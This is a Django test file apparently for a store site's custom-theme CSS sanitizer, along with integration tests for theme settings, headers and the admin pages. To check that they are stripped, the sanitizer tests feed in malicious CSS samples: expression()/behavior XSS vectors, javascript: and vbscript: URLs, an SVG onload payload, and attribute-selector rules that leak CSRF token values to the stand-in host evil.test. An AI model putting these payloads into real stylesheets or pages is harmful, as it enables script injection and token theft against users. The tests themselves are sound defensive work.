"""Consolidated theme sanitizer security tests and custom themes integration tests."""
import base64
from io import BytesIO
from unittest import mock
from unittest.mock import patch

from django.contrib.admin.sites import AdminSite
from django.core.cache import cache
from django.test import RequestFactory, SimpleTestCase, TestCase, override_settings
from django.urls import reverse
from django.utils.safestring import SafeString
from PIL import Image

from apps.core.admin import CustomThemeAdmin, CustomThemeAssetInline
from apps.core.models import CustomTheme, CustomThemeAsset
from apps.core.theme_sanitizer import (
    LUNASPIRE_ORIGIN_PLACEHOLDER,
    MAX_RAW_CSS_BYTES,
    MAX_RULES,
    STATIC_IMG_PLACEHOLDER,
    render_runtime_css,
    sanitize_theme_css,
)
from apps.core.themes import get_available_user_custom_themes, resolve_active_theme
from apps.user.models import User
from tests.helpers import make_app, make_user


def _make_png_data_uri(width=4, height=4) -> str:
    buf = BytesIO()
    Image.new("RGBA", (width, height), (255, 0, 0, 255)).save(buf, format="PNG")
    return f"data:image/png;base64,{base64.b64encode(buf.getvalue()).decode('ascii')}"


class ThemeSanitizerSecurityTests(SimpleTestCase):
    def test_strips_ie6_xss_vectors_and_obfuscation(self):
        malicious_css = r"""
        * html img {
            behavior: expression(alert('xss'));
            -ms-behavior: url("https://evil.test/evil.htc");
            -moz-binding: url("https://evil.test/xbl.xml#xss");
            width: e\78 pression(alert(1));
            height: expr/**/ession(alert(2));
            background-image: url(javascript:alert(3));
            background: url("vbscript:msgbox(1)");
            filter: progid:DXImageTransform.Microsoft.AlphaImageLoader(src='https://evil.test/a.png');
            color: #ff0000;
        }
        """
        result = sanitize_theme_css(malicious_css)
        lowered = result.css.lower()
        for bad in ("expression", "behavior", "-moz-binding", "javascript:", "vbscript:", "progid:", "evil.test"):
            self.assertNotIn(bad, lowered)
        self.assertIn("color: #ff0000", lowered)
        self.assertTrue(result.warnings)

    def test_blocks_exfiltration_at_rules_and_selectors(self):
        malicious_css = """
        @import url("https://evil.test/leak.css");
        @font-face { font-family: Leak; src: url("https://evil.test/font.woff2"); }
        input[name="csrfmiddlewaretoken"][value^="a"] { background: url("https://evil.test/a"); }
        input[value^="b"] { background-color: #111; }
        meta[content^="secret"] { display: block; }
        div[data-csrf="1"] { color: red; }
        a::after { content: attr(href); }
        a.safe { color: #b4c7d9; }
        """
        result = sanitize_theme_css(malicious_css)
        lowered = result.css.lower()
        for bad in ("@import", "@font-face", "csrfmiddlewaretoken", "[value", "[content", "data-csrf", "attr(", "evil.test"):
            self.assertNotIn(bad, lowered)
        self.assertIn("a.safe", lowered)
        self.assertIn("color: #b4c7d9", lowered)

    def test_blocks_external_urls_and_svg_data_uris(self):
        svg_b64 = base64.b64encode(b"<svg onload=alert(1)></svg>").decode("ascii")
        css = f"""
        body {{ background-image: url("https://external.example.com/bg.png"); background-color: #152f56; }}
        .logo {{ background: url("data:image/svg+xml;base64,{svg_b64}"); }}
        .bad {{ background: url("data:image/png;base64,bm90LWEtcG5n"); }}
        """
        result = sanitize_theme_css(css, allowed_spire_hosts={"spire.lunastore.app"})
        for bad in ("external.example.com", "svg+xml", "bm90LWEtcG5n"):
            self.assertNotIn(bad, result.css)
        self.assertIn("background-color: #152f56", result.css)

    def test_allows_safe_features_and_rewrites_urls(self):
        css = f"""
        /* ==UserStyle== @name Test ==/UserStyle== */
        @-moz-document domain("lunastore.app") {{
            body {{ background: #020f23 url("{_make_png_data_uri()}"); }}
            .header {{ background: #3f78d6 url("asset:header-banner") no-repeat; }}
            .legacy-sprite {{ background-image: url("../img/xhead1.e92280f6c255.png"); }}
            .spire-img {{ background-image: url("https://spire.ru.lunastore.app/public/aa/bb/test.png"); }}
            .shim {{ filter: alpha(opacity=0); }}
            div[style*="width: 280px"] {{ width: 330px !important; }}
            @media screen and (max-width: 800px) {{ .container {{ width: 95%; }} }}
            @keyframes pulse {{ from {{ opacity: 0.5; }} to {{ opacity: 1; }} }}
        }}
        """
        result = sanitize_theme_css(
            css,
            asset_map={"header-banner": "public/0c/b1/banner.png"},
            allowed_spire_hosts={"spire.lunastore.app", "spire.ru.lunastore.app"},
        )
        self.assertIn('url("data:image/png;base64,', result.css)
        self.assertIn(f'url("{LUNASPIRE_ORIGIN_PLACEHOLDER}/public/0c/b1/banner.png")', result.css)
        self.assertIn(f'url("{STATIC_IMG_PLACEHOLDER}/xhead1.png")', result.css)
        self.assertIn(f'url("{LUNASPIRE_ORIGIN_PLACEHOLDER}/public/aa/bb/test.png")', result.css)
        self.assertIn("filter: alpha(opacity=0)", result.css)
        self.assertIn("div[style*=", result.css)
        self.assertIn("@media screen", result.css)
        self.assertIn("@keyframes pulse", result.css)
        self.assertNotIn("@-moz-document", result.css)
        self.assertEqual(len(result.css_hash), 16)

        with mock.patch("apps.core.theme_sanitizer.staticfiles_storage.url", side_effect=lambda name: f"/staticfiles/{name}"):
            runtime = render_runtime_css(result.css, spire_origin="//spire.ru.lunastore.app")
        self.assertIn('url("//spire.ru.lunastore.app/public/0c/b1/banner.png")', runtime)
        self.assertIn('url("/staticfiles/img/xhead1.png")', runtime)

    def test_rejects_oversized_css(self):
        with self.assertRaises(ValueError):
            sanitize_theme_css("a { color: red; }\n" * ((MAX_RAW_CSS_BYTES // 16) + 10))

    def test_blocks_quoted_ms_filter_progid_strings(self):
        css = """
        .x {
            -ms-filter: "progid:DXImageTransform.Microsoft.AlphaImageLoader(src='https://evil.com/x.png')";
            filter: "progid:DXImageTransform.Microsoft.Blur(pixelradius=2)";
            -webkit-filter: blur(2px);
        }
        """
        result = sanitize_theme_css(css)
        self.assertNotIn("progid", result.css.lower())
        self.assertNotIn("evil.com", result.css.lower())
        self.assertIn("-webkit-filter: blur(2px)", result.css)

    def test_blocks_literal_placeholders_and_runtime_handles_missing_static(self):
        css = f"""
        .spoof::after {{ content: "{STATIC_IMG_PLACEHOLDER}/missing.png"; }}
        .spoof2::before {{ content: "{LUNASPIRE_ORIGIN_PLACEHOLDER}/public/x.png"; }}
        .real {{ color: #fff; }}
        """
        result = sanitize_theme_css(css)
        self.assertNotIn(STATIC_IMG_PLACEHOLDER, result.css)
        self.assertNotIn(LUNASPIRE_ORIGIN_PLACEHOLDER, result.css)
        self.assertIn(".real", result.css)

        with mock.patch("apps.core.theme_sanitizer.staticfiles_storage.url", side_effect=ValueError("Missing")):
            runtime = render_runtime_css(
                f'body {{ background: url("{STATIC_IMG_PLACEHOLDER}/missing.png"); }}',
                spire_origin="//spire.lunastore.app",
            )
        self.assertEqual(runtime, 'body { background: url("/staticfiles/img/missing.png"); }')

    def test_keyframes_validates_selectors_and_enforces_rule_limit(self):
        css = """
        @keyframes pulse {
            from { opacity: 0.2; }
            50%, 100% { opacity: 1; }
            body { color: red; }
            50%, { opacity: 0.8; }
        }
        """
        result = sanitize_theme_css(css)
        self.assertIn("from {", result.css)
        self.assertIn("50%, 100% {", result.css)
        self.assertNotIn("body {", result.css)
        self.assertNotIn("0.8", result.css)

        kf_frames = "\n".join(f"{i % 100}% {{ opacity: 0.5; }}" for i in range(MAX_RULES + 50))
        big_result = sanitize_theme_css(f"@keyframes big {{\n{kf_frames}\n}}")
        self.assertLessEqual(big_result.rules_count, MAX_RULES)
        self.assertTrue(big_result.warnings)


@override_settings(
    ALLOWED_HOSTS=["testserver", "localhost", "127.0.0.1", "ru.lunastore.app"],
    CONSTANCE_BACKEND="constance.backends.memory.MemoryBackend",
    MEILISEARCH_ENABLED=False,
    RATELIMIT_BACKEND="memory",
    LUNASPIRE_URL="spire.lunastore.app",
    LUNASPIRE_SECRET_KEY="test-cdn-secret-at-least-32-characters",
)
class CustomThemesIntegrationTests(TestCase):
    @classmethod
    def setUpTestData(cls):
        cls.user = make_user("customthemeuser", "customtheme@example.com", "Password123!")
        cls.staff = make_user("themestaff", "themestaff@example.com", "Password123!", is_staff=True)
        cls.superuser = User.objects.create_superuser("themesuperuser", "themesuperuser@example.com", "Password123!")
        cls.global_theme = CustomTheme.objects.create(
            slug="glutastore", name="Glutastore", description="Dark blue theme", author_name="koke228",
            scope=CustomTheme.SCOPE_GLOBAL, is_active=True,
            raw_css='body { background: #020f23; } .header { background: url("asset:hdr"); }',
        )
        CustomThemeAsset.objects.create(theme=cls.global_theme, key="hdr", cdn_path="public/aa/bb/hdr.png")
        cls.global_theme.rebuild_sanitized_css(save=True)

        cls.app_theme = CustomTheme.objects.create(
            slug="exclusive-red", name="Exclusive Red", scope=CustomTheme.SCOPE_APP_ONLY, is_active=True,
            raw_css='body { background: #e60c00; } .header { background: url("asset:banner"); }',
        )
        CustomThemeAsset.objects.create(theme=cls.app_theme, key="banner", cdn_path="public/cc/dd/banner.png")
        cls.app_theme.rebuild_sanitized_css(save=True)

        cls.modern_theme = CustomTheme.objects.create(
            slug="modern-only", name="Modern Only", scope=CustomTheme.SCOPE_GLOBAL,
            is_active=True, requires_modern_browser=True, raw_css="body { background: #112233; }",
        )
        cls.app_with_theme = make_app(cls.staff, "ExclusiveApp", "App with exclusive theme", custom_theme=cls.app_theme)
        cls.app_plain = make_app(cls.staff, "PlainApp", "App without exclusive theme")

    def setUp(self):
        super().setUp()
        cache.clear()

    def test_settings_ui_lists_only_global_and_both_active_themes_and_persists_selection(self):
        self.client.force_login(self.user)
        html = self.client.get(reverse("settings_ui")).content.decode("utf-8")
        self.assertIn('value="custom:glutastore"', html)
        self.assertNotIn('value="custom:exclusive-red"', html)

        self.assertEqual(self.client.post(
            reverse("settings_ui"),
            {"action": "theme", "theme": "custom:glutastore", "show_app_themes_present": "1", "show_app_themes": "1"},
        ).status_code, 302)
        self.user.refresh_from_db()
        self.assertEqual(self.user.custom_theme_id, self.global_theme.id)
        self.assertTrue(self.user.show_app_themes)

        page_html = self.client.get(reverse("index")).content.decode("utf-8")
        self.assertIn(f'id="custom-theme-css" href="{self.global_theme.stylesheet_url}"', page_html)
        self.assertIn('data-custom-active="1"', page_html)
        self.assertNotIn('id="darkthm-css"', page_html)

    def test_custom_theme_css_endpoint_headers_geoip_and_404(self):
        url = self.global_theme.stylesheet_url
        resp = self.client.get(url)
        self.assertEqual(resp.status_code, 200)
        self.assertEqual(resp.headers["Content-Type"], "text/css; charset=utf-8")
        self.assertEqual(resp.headers["X-Content-Type-Options"], "nosniff")
        self.assertEqual(resp.headers["Content-Security-Policy"], "default-src 'none'")
        self.assertIn("immutable", resp.headers["Cache-Control"])
        self.assertIn("Host", resp.headers["Vary"])
        self.assertIn('url("//spire.lunastore.app/public/aa/bb/hdr.png")', resp.content.decode("utf-8"))

        with patch("apps.core.utils.get_geo_domains", return_value={"SPIRE_URL": "//spire.ru.lunastore.app"}):
            ru_resp = self.client.get(url, HTTP_HOST="ru.lunastore.app")
        self.assertEqual(ru_resp.status_code, 200)
        self.assertIn('url("//spire.ru.lunastore.app/public/aa/bb/hdr.png")', ru_resp.content.decode("utf-8"))

        bad_hash_url = reverse("custom_theme_css", kwargs={"slug": "glutastore", "css_hash": "deadbeefdeadbeef"})
        self.assertEqual(self.client.get(bad_hash_url).status_code, 404)

        self.global_theme.is_active = False
        self.global_theme.save(update_fields=["is_active"])
        self.assertEqual(self.client.get(url).status_code, 404)

    def test_app_exclusive_theme_overrides_user_theme_and_respects_toggle(self):
        self.user.custom_theme = self.global_theme
        self.user.theme = "classic_dark"
        self.user.show_app_themes = True
        self.user.save(update_fields=["custom_theme", "theme", "show_app_themes"])
        self.client.force_login(self.user)

        app_html = self.client.get(f"{reverse('app')}?id={self.app_with_theme.id}").content.decode("utf-8")
        self.assertIn(f'id="custom-theme-css" href="{self.app_theme.stylesheet_url}"', app_html)
        self.assertIn("theme-app-exclusive", app_html)
        self.assertNotIn('id="darkthm-css"', app_html)
        self.assertLess(app_html.index("stpage.css"), app_html.index("custom-theme-css"))

        self.assertIn(
            f'id="custom-theme-css" href="{self.app_theme.stylesheet_url}"',
            self.client.get(f"{reverse('download')}?id={self.app_with_theme.id}").content.decode("utf-8"),
        )
        self.assertIn(
            f'id="custom-theme-css" href="{self.global_theme.stylesheet_url}"',
            self.client.get(f"{reverse('app')}?id={self.app_plain.id}").content.decode("utf-8"),
        )

        self.client.post(reverse("settings_ui"), {"action": "theme", "theme": "custom:glutastore", "show_app_themes_present": "1"})
        self.user.refresh_from_db()
        self.assertFalse(self.user.show_app_themes)
        self.assertIn(
            f'id="custom-theme-css" href="{self.global_theme.stylesheet_url}"',
            self.client.get(f"{reverse('app')}?id={self.app_with_theme.id}").content.decode("utf-8"),
        )

    def test_safe_routes_and_safe_theme_param_disable_custom_themes(self):
        self.user.custom_theme = self.global_theme
        self.user.save(update_fields=["custom_theme"])
        self.client.force_login(self.user)
        for url in (
            reverse("settings_security"),
            f"{reverse('settings_ui')}?safe_theme=1",
            f"{reverse('app')}?id={self.app_with_theme.id}&safe_theme=1",
        ):
            resp = self.client.get(url)
            self.assertEqual(resp.status_code, 200)
            self.assertNotIn('id="custom-theme-css"', resp.content.decode("utf-8"))

        self.client.logout()
        for url in (reverse("login"), reverse("register"), reverse("invite_code")):
            with self.subTest(url=url):
                resp = self.client.get(url, follow=True)
                self.assertEqual(resp.status_code, 200)
                self.assertNotIn('id="custom-theme-css"', resp.content.decode("utf-8"))

    def test_modern_only_custom_theme_falls_back_in_ie6(self):
        self.user.custom_theme = self.modern_theme
        self.user.theme = "classic_light"
        self.user.save(update_fields=["custom_theme", "theme"])
        self.client.force_login(self.user)

        ie6_resp = self.client.get(reverse("index"), HTTP_USER_AGENT="Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)")
        self.assertNotIn('id="custom-theme-css"', ie6_resp.content.decode("utf-8"))
        modern_resp = self.client.get(reverse("index"), HTTP_USER_AGENT="Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
        self.assertIn(f'id="custom-theme-css" href="{self.modern_theme.stylesheet_url}"', modern_resp.content.decode("utf-8"))

    def test_theme_upload_tokens_require_staff(self):
        for user, expected_status in ((self.user, 403), (self.staff, 200)):
            self.client.force_login(user)
            for target in ("theme_preview", "theme_asset"):
                resp = self.client.get(reverse("web-public-upload-token"), {"target": target})
                self.assertEqual(resp.status_code, expected_status)
                if expected_status == 200:
                    self.assertIn("upload_token", resp.json())

    def test_admin_save_related_rebuilds_sanitized_css_for_inline_assets(self):
        theme = CustomTheme.objects.create(
            slug="inline-save-test", name="Inline Save Test", scope=CustomTheme.SCOPE_GLOBAL,
            raw_css='.header { background: url("asset:logo"); }',
        )
        self.assertNotIn("public/11/22/logo.png", theme.sanitized_css)
        CustomThemeAsset.objects.create(theme=theme, key="logo", cdn_path="public/11/22/logo.png")

        admin_instance = CustomThemeAdmin(CustomTheme, AdminSite())
        request = RequestFactory().post("/")
        request.user = self.staff
        form = admin_instance.get_form(request, obj=theme)(instance=theme)
        form.instance = theme
        formset = CustomThemeAssetInline(CustomTheme, AdminSite()).get_formset(request, obj=theme)(instance=theme)
        formset.new_objects = []
        formset.changed_objects = []
        formset.deleted_objects = []
        with patch("django.contrib.admin.ModelAdmin.save_related"):
            admin_instance.save_related(request, form, [formset], change=True)

        theme.refresh_from_db()
        self.assertIn("public/11/22/logo.png", theme.sanitized_css)
        self.assertTrue(theme.css_hash)

    def test_available_themes_cache_invalidation(self):
        self.assertIn("glutastore", {t.slug for t in get_available_user_custom_themes()})
        created = CustomTheme.objects.create(
            slug="fresh-theme", name="Fresh Theme", scope=CustomTheme.SCOPE_BOTH, is_active=True, raw_css="body { color: #fff; }",
        )
        self.assertIn("fresh-theme", {t.slug for t in get_available_user_custom_themes()})
        created.delete()
        self.assertNotIn("fresh-theme", {t.slug for t in get_available_user_custom_themes()})

    @override_settings(ROOT_URLCONF="lunastore.urls_private")
    def test_admin_pages_render_and_inline_snippet_is_safe(self):
        snippet = CustomThemeAssetInline(CustomTheme, AdminSite()).css_snippet(None)
        self.assertIsInstance(snippet, SafeString)
        self.assertIn("asset:", str(snippet))

        self.client.force_login(self.superuser)
        change_resp = self.client.get(reverse("admin:core_customtheme_change", args=[self.global_theme.pk]))
        self.assertEqual(change_resp.status_code, 200)
        self.assertContains(change_resp, self.global_theme.stylesheet_url)

        list_resp = self.client.get(reverse("admin:core_customtheme_changelist"))
        self.assertEqual(list_resp.status_code, 200)

    def test_resolve_active_theme_uses_cached_global_themes_without_extra_db_queries(self):
        User.objects.filter(pk=self.user.pk).update(custom_theme=self.global_theme)
        fresh_user = User.objects.get(pk=self.user.pk)
        get_available_user_custom_themes()

        request = RequestFactory().get("/")
        request.user = fresh_user
        with self.assertNumQueries(0):
            resolved = resolve_active_theme(request)

        self.assertEqual(resolved["active_custom_theme"].pk, self.global_theme.pk)
        self.assertEqual(resolved["active_theme_source"], "user_custom")
